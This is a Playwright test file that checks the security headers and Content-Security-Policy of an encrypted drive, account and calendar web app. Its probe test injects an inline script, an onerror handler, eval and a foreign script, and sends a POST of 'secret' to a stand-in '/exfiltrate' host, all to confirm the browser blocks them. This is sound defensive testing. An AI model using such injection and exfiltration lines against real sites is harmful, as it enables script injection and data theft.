/**
 * The web apps' security headers (app_headers in web/Caddyfile, docs/security/web-headers.md),
 * as the browser gets and enforces them. For an end-to-end encrypted app the JavaScript the
 * browser runs holds the keys, so script that is not the apps' own must not run at all.
 *
 *   - Drive, Account and Calendar pages carry the policy (script-src without 'unsafe-inline' or
 *     'unsafe-eval', object-src blob: alone, base-uri, form-action, frame-ancestors), a
 *     Cross-Origin-Opener-Policy, Cross-Origin-Resource-Policy, nosniff, a referrer policy and a
 *     Permissions-Policy.
 *   - On Drive's and Account's sign-in pages, what an injected script would try is refused: an
 *     inline <script>, an inline event handler, eval, a script from another host, and sending
 *     data to another host.
 *
 * Every other spec runs under the same policy, and the run fails on any violation of it
 * (scripts/csp-check.ts). The probes here make violations on purpose, so their pages are
 * served without the policy's report-uri (the policy is otherwise the one sent).
 */
import { type Page, expect, test } from '@playwright/test';

const port = Number(process.env.PORT || 4173);
const domain = process.env.DOCS_DOMAIN || 'vaultdrive.localhost';
const elsewhere = `http://127.0.0.1:9`; // no page here is served from it

test.skip(process.env.E2E_CSP === 'report', 'E2E_CSP=report: the policy is only reported, not enforced');

const pages = [
    { app: 'Drive', url: `http://127.0.0.1:${port}/login`, probe: true },
    { app: 'Drive (signed-in build)', url: `http://drive.${domain}:${port}/`, probe: false },
    { app: 'Account', url: `http://account.${domain}:${port}/login`, probe: true },
    { app: 'Calendar', url: `http://calendar.${domain}:${port}/`, probe: false },
];

const directives = (csp: string) =>
    new Map(
        csp
            .split(';')
            .map((d) => d.trim().split(/\s+/))
            .filter((d) => d[0])
            .map(([name, ...values]) => [name, values])
    );

// Opens url with its policies as sent, less the report-uri; returns the headers as sent, and the
// policies one by one (the apps' own first; Drive adds its frame-src).
const open = async (page: Page, url: string) => {
    let sent: Record<string, string> = {};
    let policies: string[] = [];
    await page.route(url, async (route) => {
        const response = await route.fetch();
        sent = response.headers();
        policies = response
            .headersArray()
            .filter((h) => h.name.toLowerCase() === 'content-security-policy')
            .map((h) => h.value);
        const headers = { ...sent };
        // One header, the policies separated by commas: the same as several headers.
        headers['content-security-policy'] = policies.map((p) => p.replace(/; report-uri \S+/, '')).join(', ');
        await route.fulfill({ response, headers });
    });
    await page.goto(url, { waitUntil: 'domcontentloaded' });
    return { headers: sent, policies };
};

for (const { app, url, probe } of pages) {
    test(`${app}: the page carries the apps' security headers`, async ({ page }) => {
        const { headers, policies } = await open(page, url);
        expect(policies.length, 'Content-Security-Policy headers').toBeGreaterThan(0);
        const csp = directives(policies[0]);
        const script = csp.get('script-src') || [];
        expect(script, 'script-src').toContain("'self'");
        expect(script, 'script-src').not.toContain("'unsafe-inline'");
        expect(script, 'script-src').not.toContain("'unsafe-eval'");
        expect(script.filter((s) => /^'sha256-/.test(s)).length, 'inline scripts allowed by hash').toBeGreaterThan(0);
        expect(script.some((s) => s === '*' || /^(https?|data|blob):$/.test(s)), 'script-src allows a whole scheme').toBe(false);
        expect(csp.get('object-src'), 'plugins: blob: alone (PDF previews)').toEqual(['blob:']);
        expect(csp.get('base-uri')).toEqual(["'self'"]);
        expect(csp.get('form-action')).toEqual(["'self'"]);
        expect(csp.get('default-src')).toEqual(["'self'"]);
        expect(csp.get('frame-ancestors')?.[0]).toBe("'self'");
        for (const d of ['connect-src', 'img-src', 'frame-src', 'worker-src']) {
            expect(csp.get(d)?.some((s) => s === '*' || /^https?:$/.test(s)), `${d} allows any host`).toBe(false);
        }
        expect(headers['cross-origin-opener-policy']).toBe('same-origin');
        expect(headers['cross-origin-resource-policy']).toBe('same-site');
        expect(headers['x-content-type-options']).toBe('nosniff');
        expect(headers['referrer-policy']).toBe('strict-origin-when-cross-origin');
        expect(headers['permissions-policy']).toContain('camera=()');
        expect(headers['permissions-policy']).toContain('microphone=()');
    });

    if (!probe) {
        continue;
    }

    test(`${app}: script that is not the app's own does not run`, async ({ page }) => {
        await open(page, url);
        const result = await page.evaluate(async (other) => {
            const w = window as unknown as Record<string, unknown>;
            const violations: string[] = [];
            document.addEventListener('securitypolicyviolation', (e) => violations.push(e.effectiveDirective));
            const settle = () => new Promise((r) => setTimeout(r, 500));

            const inline = document.createElement('script');
            inline.textContent = 'window.__cspInline = true;';
            document.head.appendChild(inline);

            const holder = document.createElement('div');
            holder.innerHTML = '<img src="data:," onerror="window.__cspHandler = true">';
            document.body.appendChild(holder);

            // In a task of the page's own: code that Playwright evaluates may use eval whatever
            // the policy (DevTools' allowUnsafeEvalBlockedByCSP), the page's later tasks may not.
            const { evalBlocked, functionBlocked } = await new Promise<{ evalBlocked: boolean; functionBlocked: boolean }>(
                (resolve) =>
                    setTimeout(() => {
                        let e = false;
                        let f = false;
                        try {
                            // eslint-disable-next-line no-eval
                            (0, eval)('window.__cspEval = true');
                        } catch {
                            e = true;
                        }
                        try {
                            new Function('return 1')();
                        } catch {
                            f = true;
                        }
                        resolve({ evalBlocked: e, functionBlocked: f });
                    }, 0)
            );

            const foreign = document.createElement('script');
            foreign.src = `${other}/x.js`;
            document.head.appendChild(foreign);

            let fetchBlocked = false;
            try {
                await fetch(`${other}/exfiltrate`, { method: 'POST', body: 'secret', mode: 'no-cors' });
            } catch {
                fetchBlocked = true;
            }
            await settle();
            holder.remove();
            return {
                inline: w.__cspInline === true,
                handler: w.__cspHandler === true,
                eval: w.__cspEval === true || !evalBlocked,
                function: !functionBlocked,
                fetch: !fetchBlocked,
                violations: [...new Set(violations)].sort(),
            };
        }, elsewhere);
        expect(result.inline, 'an injected inline script ran').toBe(false);
        expect(result.handler, 'an inline event handler ran').toBe(false);
        expect(result.eval, 'eval ran').toBe(false);
        expect(result.function, 'new Function ran').toBe(false);
        expect(result.fetch, 'a request to another host was sent').toBe(false);
        expect(result.violations, 'violations the page saw').toContain('connect-src');
        expect(result.violations.some((d) => d.startsWith('script-src')), 'a script-src violation').toBe(true);
    });
}
